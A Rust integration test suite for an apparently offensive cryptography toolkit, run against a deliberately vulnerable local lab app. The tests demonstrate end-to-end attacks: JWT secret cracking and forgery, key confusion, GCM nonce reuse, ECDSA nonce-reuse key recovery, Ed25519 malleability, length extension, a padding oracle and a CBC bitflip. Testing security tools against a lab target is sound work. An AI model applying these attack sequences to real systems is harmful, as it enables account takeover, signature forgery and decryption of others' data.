use lantern_tools::ctx::ToolCtx;
use lantern_tools::tools::crypto_exploit::CryptoExploit;
use lantern_tools::registry::Tool;
use lantern_tools::tools::jwt::JwtAnalyze;
use serde_json::{json, Value};
use std::process::{Child, Command, Stdio};
use std::sync::Arc;

const BASE: &str = "http://127.0.0.1:8807";

static RANGE_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

struct ProcLock(std::path::PathBuf);
impl ProcLock {
    fn acquire(name: &str) -> ProcLock {
        let path = std::env::temp_dir().join(name);
        let mut waited = 0u64;
        while std::fs::create_dir(&path).is_err() {
            std::thread::sleep(std::time::Duration::from_millis(500));
            waited += 500;
            if waited > 900_000 {
                let _ = std::fs::remove_dir_all(&path);
            }
        }
        ProcLock(path)
    }
}
impl Drop for ProcLock {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

const AUTH: &str = "ERO-2026-200, range night, operator GO in-session";

struct Range {
    app: Child,
}

impl Drop for Range {
    fn drop(&mut self) {
        let _ = Command::new(env!("CARGO_BIN_EXE_lantern"))
            .args(["range", "down"])
            .stdout(Stdio::null())
            .status();
        let _ = self.app.kill();
    }
}

fn workspace_root() -> std::path::PathBuf {
    std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .canonicalize()
        .unwrap()
}

fn range_up() -> (std::sync::MutexGuard<'static, ()>, Range) {
    let guard = RANGE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let _proc = ProcLock::acquire("lantern-range-killchain.lock");
    let root = workspace_root();
    Command::new(env!("CARGO_BIN_EXE_lantern"))
        .args(["range", "up"])
        .current_dir(&root)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
        .expect("range up");
    let root = workspace_root();
    let _ = Command::new("pkill").args(["-f", "crypto-app/app.py"]).status();
    for _ in 0..40 {
        if std::net::TcpStream::connect("127.0.0.1:8807").is_err() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(250));
    }
    let app = Command::new("python3")
        .args(["-u", "range/crypto-app/app.py"])
        .current_dir(&root)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("crypto-app");
    let mut up = false;
    for _ in 0..120 {
        if http("GET", "/api/version", None, None).is_ok() {
            up = true;
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(250));
    }
    assert!(up, "crypto-app did not come up on 8807");
    (guard, Range { app })
}

fn http(method: &str, path: &str, query: Option<&str>, body: Option<&Value>) -> Result<(u16, String), String> {
    http_with_header(method, path, query, body, None)
}

fn http_with_header(method: &str, path: &str, query: Option<&str>, body: Option<&Value>, bearer: Option<&str>) -> Result<(u16, String), String> {
    use std::io::{Read, Write};
    let full = match query {
        Some(q) => format!("{path}?{q}"),
        None => path.to_string(),
    };
    let mut stream = std::net::TcpStream::connect("127.0.0.1:8807").map_err(|e| e.to_string())?;
    let auth = bearer.map(|b| format!("Authorization: Bearer {b}\r\n")).unwrap_or_default();
    let req = match body {
        Some(b) => format!(
            "{method} {full} HTTP/1.1\r\nHost: 127.0.0.1:8807\r\n{auth}Content-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            b.to_string().len(),
            b
        ),
        None => format!("{method} {full} HTTP/1.1\r\nHost: 127.0.0.1:8807\r\n{auth}Connection: close\r\n\r\n"),
    };
    stream.write_all(req.as_bytes()).map_err(|e| e.to_string())?;
    let mut resp = String::new();
    stream.read_to_string(&mut resp).map_err(|e| e.to_string())?;
    let status: u16 = resp
        .split_whitespace()
        .nth(1)
        .and_then(|s| s.parse().ok())
        .unwrap_or(0);
    let body = resp
        .split("\r\n\r\n")
        .nth(1)
        .unwrap_or("")
        .to_string();
    Ok((status, body))
}

fn crypto_ctx(tag: &str) -> ToolCtx {
    use std::sync::atomic::{AtomicU32, Ordering};
    static SEQ: AtomicU32 = AtomicU32::new(0);
    let n = SEQ.fetch_add(1, Ordering::Relaxed);
    let mut config = lantern_core::config::Config::load().unwrap();
    config.paths = lantern_core::config::Paths::new(
        std::env::temp_dir().join(format!("lantern-killchain-{tag}-{}-{n}", std::process::id())),
    );
    config.paths.ensure().unwrap();
    let db = Arc::new(lantern_core::storage::Db::open(&config.paths.db()).unwrap());
    let budget = Arc::new(lantern_core::budget::Budget::new(config.data_cap_bytes, 0));
    let scope = Arc::new(lantern_core::scope::Scope::parse("127.0.0.1").unwrap());
    let flow = format!("flw_killchain_{tag}_{n}");
    db.create_flow(&flow, "127.0.0.1", "127.0.0.1", &json!({})).unwrap();
    ToolCtx::new(Arc::new(config), db, budget, scope, Some(flow), true).unwrap()
}

fn run_crypto(tag: &str, input: Value) -> Value {
    let ctx = crypto_ctx(tag);
    let out = tokio::runtime::Runtime::new()
        .unwrap()
        .block_on(CryptoExploit.execute(input, &ctx))
        .unwrap_or_else(|e| panic!("{tag} failed: {e}"));
    assert!(out.ok, "{tag} not ok: {}", out.summary);
    out.data
}

#[test]
fn killchain_jwt_weak_secret_then_admin() {
    let (_guard, _range) = range_up();
    let (status, body) = http(
        "POST",
        "/api/jwt/login",
        None,
        Some(&json!({"user": "operator", "password": "Operator2025!"})),
    )
    .unwrap();
    assert_eq!(status, 200, "{body}");
    let token: String = serde_json::from_str::<Value>(&body).unwrap()["token"]
        .as_str()
        .unwrap()
        .into();

    let ctx = crypto_ctx("jwt-crack");
    let cracked = tokio::runtime::Runtime::new()
        .unwrap()
        .block_on(JwtAnalyze.execute(
            json!({"token": token, "crack": true, "authorization": AUTH}),
            &ctx,
        ))
        .unwrap();
    let secret = cracked.data["crack"]["secret"].as_str().unwrap_or("").to_string();
    assert_eq!(secret, "hello123", "cracked: {}", cracked.data["crack"]);

    let forged = run_crypto(
        "jwt-forge",
        json!({
            "action": "forge-jwt",
            "authorization": AUTH,
            "claims": {"user": "operator", "role": "admin"},
            "alg": "HS256",
            "secret": secret,
            "verify_url": format!("{BASE}/api/jwt/profile"),
        }),
    );
    assert_eq!(forged["verify"]["status"].as_u64(), Some(200), "{forged}");
    let token_out = forged["token"].as_str().unwrap();
    assert!(!token_out.is_empty(), "no token in output: {forged}");
    let (ps, pb) = http_with_header("GET", "/api/jwt/profile", None, None, Some(token_out)).unwrap();
    assert_eq!(ps, 200, "{pb}");
    let profile: Value = serde_json::from_str(&pb).unwrap();
    assert_eq!(profile["role"].as_str(), Some("admin"), "{profile}");
    assert!(profile["admin_panel"].as_str().is_some(), "{profile}");
}

#[test]
fn killchain_jwt_pubkey_confusion_admin() {
    let (_guard, _range) = range_up();
    let (_, body) = http("GET", "/api/jwt/pubkey", None, None).unwrap();
    let pem: String = serde_json::from_str::<Value>(&body).unwrap()["pem"]
        .as_str()
        .unwrap()
        .into();

    let forged = run_crypto(
        "jwt-confusion",
        json!({
            "action": "forge-jwt",
            "authorization": AUTH,
            "claims": {"user": "attacker", "role": "admin"},
            "alg": "HS256",
            "confusion_pubkey_pem": pem,
            "verify_url": format!("{BASE}/api/jwt/profile"),
        }),
    );
    assert_eq!(forged["verify"]["status"].as_u64(), Some(200), "{forged}");
    let token_out = forged["token"].as_str().unwrap();
    let (ps, pb) = http_with_header("GET", "/api/jwt/profile", None, None, Some(token_out)).unwrap();
    assert_eq!(ps, 200, "{pb}");
    let profile: Value = serde_json::from_str(&pb).unwrap();
    assert_eq!(profile["role"].as_str(), Some("admin"), "{profile}");
    assert!(profile["admin_panel"].as_str().is_some(), "admin panel reached via confusion: {profile}");
}

#[test]
fn killchain_gcm_nonce_reuse_keystream() {
    let (_guard, mut _range) = range_up();
    let pt1 = "transfer 50000 yuan to account 88";
    let (s1, b1) = http("POST", "/api/gcm/seal", None, Some(&json!({"pt_b64": base64(pt1)}))).unwrap();
    assert_eq!(s1, 200, "{b1}");
    let msgs1: Vec<Value> = serde_json::from_str::<Value>(&http("GET", "/api/gcm/messages", None, None).unwrap().1)
        .unwrap()["messages"]
        .as_array()
        .unwrap()
        .clone();

    _range.app.kill().unwrap();
    let root = workspace_root();
    for _ in 0..40 {
        if std::net::TcpStream::connect("127.0.0.1:8807").is_err() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(250));
    }
    let app = Command::new("python3")
        .args(["-u", "range/crypto-app/app.py"])
        .current_dir(&root)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    std::thread::sleep(std::time::Duration::from_millis(1200));
    let pt2 = "transfer 99999 yuan to account 12";
    let (s2, b2) = http("POST", "/api/gcm/seal", None, Some(&json!({"pt_b64": base64(pt2)}))).unwrap();
    assert_eq!(s2, 200, "{b2}");
    let msgs2: Vec<Value> = serde_json::from_str::<Value>(&http("GET", "/api/gcm/messages", None, None).unwrap().1)
        .unwrap()["messages"]
        .as_array()
        .unwrap()
        .clone();
    let n1 = msgs1.last().unwrap()["nonce"].as_str().unwrap();
    let n2 = msgs2.last().unwrap()["nonce"].as_str().unwrap();
    assert_eq!(n1, n2, "nonce reuse across restart is the flaw");

    let ct1 = msgs1.last().unwrap()["ct"].as_str().unwrap();
    let ct2 = msgs2.last().unwrap()["ct"].as_str().unwrap();
    let rec = run_crypto(
        "keystream",
        json!({
            "action": "keystream-recover",
            "authorization": AUTH,
            "known_plaintext": hexs(pt1),
            "known_ciphertext": hex::encode(b64d(ct1)),
            "target_ciphertext": hex::encode(b64d(ct2)),
        }),
    );
    let recovered = rec["recovered"]["utf8_lossy"].as_str().unwrap_or("");
    assert_eq!(recovered, pt2, "keystream recovery: {rec}");
}

fn base64(s: &str) -> String {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let b = s.as_bytes();
    let mut out = String::new();
    for chunk in b.chunks(3) {
        let n = (chunk[0] as u32) << 16 | (chunk.get(1).copied().unwrap_or(0) as u32) << 8 | chunk.get(2).copied().unwrap_or(0) as u32;
        out.push(T[(n >> 18) as usize & 63] as char);
        out.push(T[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 { T[(n >> 6) as usize & 63] as char } else { '=' });
        out.push(if chunk.len() > 2 { T[n as usize & 63] as char } else { '=' });
    }
    out
}

#[test]
fn killchain_ecdsa_same_nonce_key_recovery() {
    let (_guard, _range) = range_up();
    let sig1: Value = serde_json::from_str(
        &http("POST", "/api/ecdsa/sign", None, Some(&json!({"msg_hex": hexs("msg one")})))
            .unwrap()
            .1,
    )
    .unwrap();
    for _ in 0..4 {
        let _ = http("POST", "/api/ecdsa/sign", None, Some(&json!({"msg_hex": "66696c6c6572"}))).unwrap();
    }
    let sig2: Value = serde_json::from_str(
        &http("POST", "/api/ecdsa/sign", None, Some(&json!({"msg_hex": hexs("msg six")})))
            .unwrap()
            .1,
    )
    .unwrap();
    assert_eq!(sig1["r"].as_str(), sig2["r"].as_str(), "k repeats every 5 signs");
    assert_eq!(sig1["k_index"].as_u64(), sig2["k_index"].as_u64());

    let pubk: Value = serde_json::from_str(&http("GET", "/api/ecdsa/pubkey", None, None).unwrap().1).unwrap();
    let rec = run_crypto(
        "ecdsa-recover",
        json!({
            "action": "recover-ecdsa-key",
            "authorization": AUTH,
            "r": sig1["r"], "s1": sig1["s"], "s2": sig2["s"],
            "z1": sig1["z"], "z2": sig2["z"],
            "curve": "secp256k1",
            "verify_pubkey": format!("{}{}", pubk["x"].as_str().unwrap(), pubk["y"].as_str().unwrap()),
            "forge_message": hexs("forged by lantern"),
        }),
    );
    assert!(rec["private_key"].as_str().is_some(), "{rec}");
    assert_eq!(
        rec["forged"]["verified_against_provided_pubkey"].as_bool(),
        Some(true),
        "forged sig verifies against the target pubkey: {rec}"
    );
}

fn hexs(s: &str) -> String {
    hex::encode(s.as_bytes())
}

#[test]
fn killchain_ed25519_malleability_accepted() {
    let (_guard, _range) = range_up();
    let signed: Value = serde_json::from_str(
        &http("POST", "/api/ed25519/sign", None, Some(&json!({"msg_hex": hexs("payroll batch 7")})))
            .unwrap()
            .1,
    )
    .unwrap();
    let sig = signed["sig"].as_str().unwrap();
    let msg = hexs("payroll batch 7");

    let (vs, vb) = http("POST", "/api/ed25519/verify", None, Some(&json!({"sig_hex": sig, "msg_hex": msg}))).unwrap();
    assert_eq!(vs, 200, "{vb}");

    let mal = run_crypto(
        "ed-mal",
        json!({"action": "ed25519-malleability", "authorization": AUTH, "signature": sig, "message": msg}),
    );
    let second = mal["second_signature"].as_str().unwrap();
    let (vs2, vb2) = http("POST", "/api/ed25519/verify", None, Some(&json!({"sig_hex": second, "msg_hex": msg}))).unwrap();
    assert_eq!(vs2, 200, "malleated s+L signature ACCEPTED by the target: {vb2}");
}

#[test]
fn killchain_length_extension_forge() {
    let (_guard, _range) = range_up();
    let (_, sl) = http("GET", "/api/mac/secretlen", None, None).unwrap();
    let secret_len: u64 = serde_json::from_str::<Value>(&sl).unwrap()["secret_len"].as_u64().unwrap();
    let signed: Value = serde_json::from_str(
        &http("POST", "/api/mac/sign", None, Some(&json!({"msg_hex": hexs("approve payment list")})))
            .unwrap()
            .1,
    )
    .unwrap();
    let mac = signed["mac"].as_str().unwrap();

    let forged = run_crypto(
        "len-ext",
        json!({
            "action": "length-extension",
            "authorization": AUTH,
            "mac": mac,
            "original_msg": "approve payment list",
            "append_data": "&role=admin",
            "secret_len": secret_len,
        }),
    );
    let pairs = forged["candidates"].as_array().cloned().unwrap_or_default();
    assert!(!pairs.is_empty(), "{forged}");
    let mut accepted = false;
    for cand in &pairs {
        let (vs, vb) = http(
            "POST",
            "/api/mac/verify",
            None,
            Some(&json!({"msg_hex": cand["forged_msg_hex"], "mac_hex": cand["forged_mac"]})),
        )
        .unwrap();
        if vs == 200 {
            accepted = true;
            break;
        }
    }
    assert!(accepted, "no length-extended forgery accepted: {forged}");
}

#[test]
fn killchain_padding_oracle_recovers_plaintext() {
    let (_guard, _range) = range_up();
    let (_, tb) = http("GET", "/api/cbc/token", Some("user=rangeuser"), None).unwrap();
    let token: String = serde_json::from_str::<Value>(&tb).unwrap()["token"]
        .as_str()
        .unwrap()
        .into();
    let raw = b64d(&token);
    let (iv, ct) = (raw[..16].to_vec(), raw[16..].to_vec());

    let rec = run_crypto(
        "pad-oracle",
        json!({
            "action": "padding-oracle",
            "authorization": AUTH,
            "url": format!("{BASE}/api/cbc/decrypt"),
            "method": "GET",
            "ciphertext_param": "ct_b64",
            "iv_param": "iv_b64",
            "iv": b64e(&iv),
            "ciphertext": b64e(&ct),
            "block_size": 16,
            "max_requests": 4608,
        }),
    );
    assert_eq!(rec["bytes_recovered"].as_u64(), Some(16), "oracle recovered nothing: {rec}");
    assert_eq!(rec["complete"].as_bool(), Some(true), "{rec}");
    let block_hex = rec["recovered_block"]["hex"].as_str().unwrap();
    let block = hex::decode(block_hex).unwrap();
    let pad = block[15] as usize;
    assert!(pad >= 1 && pad <= 16, "recovered padding byte implausible: {block_hex}");
    assert!(block[16 - pad..].iter().all(|b| *b as usize == pad), "padding structure wrong: {block_hex}");
    assert!(rec["requests_used"].as_u64().unwrap_or(0) > 0);
}

fn b64e(b: &[u8]) -> String {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in b.chunks(3) {
        let n = (chunk[0] as u32) << 16 | (chunk.get(1).copied().unwrap_or(0) as u32) << 8 | chunk.get(2).copied().unwrap_or(0) as u32;
        out.push(T[(n >> 18) as usize & 63] as char);
        out.push(T[(n >> 12) as usize & 63] as char);
        out.push(if chunk.len() > 1 { T[(n >> 6) as usize & 63] as char } else { '=' });
        out.push(if chunk.len() > 2 { T[n as usize & 63] as char } else { '=' });
    }
    out
}

fn b64d(s: &str) -> Vec<u8> {
    fn val(c: u8) -> Option<u32> {
        match c {
            b'A'..=b'Z' => Some((c - b'A') as u32),
            b'a'..=b'z' => Some((c - b'a') as u32 + 26),
            b'0'..=b'9' => Some((c - b'0') as u32 + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    }
    let bytes: Vec<u8> = s.bytes().filter(|c| val(*c).is_some()).collect();
    let mut out = Vec::new();
    for chunk in bytes.chunks(4) {
        let n = chunk.iter().fold(0u32, |acc, c| (acc << 6) | val(*c).unwrap_or(0));
        out.push((n >> 16) as u8);
        if chunk.len() > 2 {
            out.push((n >> 8) as u8);
        }
        if chunk.len() > 3 {
            out.push(n as u8);
        }
    }
    out
}

#[test]
fn killchain_cbc_bitflip_role_via_iv() {
    let (_guard, _range) = range_up();
    let (_, tb) = http("GET", "/api/cbc/token", Some("user=rangeuser&legacy=1"), None).unwrap();
    let parsed: Value = serde_json::from_str(&tb).unwrap();
    let token: String = parsed["token"].as_str().unwrap().into();
    let token_q = token.replace('+', "-").replace('/', "_").replace('=', "");
    let (vs, vb) = http(
        "GET",
        "/api/cbc/session",
        Some(&format!("token_b64={token_q}")),
        None,
    )
    .unwrap();
    assert_eq!(vs, 200, "{vb}");
    assert_eq!(
        serde_json::from_str::<Value>(&vb).unwrap()["role"].as_str(),
        Some("root")
    );

    let raw = b64d(&token);
    let (iv, ct) = (raw[..16].to_vec(), raw[16..].to_vec());
    let flip = run_crypto(
        "bitflip",
        json!({
            "action": "cbc-bitflip",
            "authorization": AUTH,
            "iv": b64e(&iv),
            "ciphertext": b64e(&ct),
            "block_index": 0,
            "from_bytes": {"offset": 9, "old": hexs("root")},
            "to_bytes": {"offset": 9, "new": hexs("admi")},
        }),
    );
    let forged_iv_hex = flip["modified_iv"].as_str().unwrap_or("");
    assert!(!forged_iv_hex.is_empty(), "no forged iv in output: {flip}");
    let mut forged = hex::decode(forged_iv_hex).unwrap();
    forged.extend_from_slice(&raw[16..]);
    let forged_token = b64e(&forged)
        .replace('+', "-")
        .replace('/', "_")
        .replace('=', "");
    let (vs2, vb2) = http(
        "GET",
        "/api/cbc/session",
        Some(&format!("token_b64={forged_token}")),
        None,
    )
    .unwrap();
    assert_eq!(vs2, 200, "bitflipped session accepted: {vb2}");
    let role = serde_json::from_str::<Value>(&vb2).unwrap()["role"].as_str().unwrap_or("").to_string();
    assert_eq!(role, "admi", "the flip landed exactly where aimed: {vb2}");
}
